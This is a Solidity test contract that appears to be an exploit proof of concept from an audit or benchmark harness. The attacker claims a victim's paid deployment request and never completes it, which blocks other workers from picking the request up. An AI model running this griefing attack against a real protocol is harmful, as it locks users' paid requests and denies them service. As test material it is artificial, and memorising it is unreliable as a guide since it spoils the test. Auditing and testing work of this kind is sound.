// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_509_L02_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF01);
    address internal worker2 = address(0xC0FFEE02);
    address internal worker3 = address(0xD00D03);
    address internal attacker = address(0xA77AC04);

    function _setup() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentRequest() private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposalA", address(0), "https://server", address(mockToken)
        );
    }

    function _createSecondProject() private returns (bytes32 pB, bytes32 reqB) {
        pB = keccak256("projectB");
        vm.prank(victim);
        reqB = blueprint.createProjectIDAndDeploymentRequest(pB, "proposalB", "https://server");
    }

    function exploit() internal override {
        _setup();

        // Victim pays the token fee and creates deployment request A on projectId.
        bytes32 reqA = _createAgentRequest();

        // Fresh project B used for the "before" probe.
        (bytes32 projectB, bytes32 reqB) = _createSecondProject();

        // Probe before: an honest worker picks up request B (must succeed).
        vm.prank(worker2);
        (bool okBefore, ) = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (projectB, reqB))
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: malicious worker grabs request A and never submits proof.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, reqA);

        // Probe after: a fresh worker can no longer pick up request A (must revert).
        vm.prank(worker3);
        (bool okAfter, ) = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (projectId, reqA))
        );
        assertFalse(okAfter, "after probe succeeded: request still pickable");
    }
}
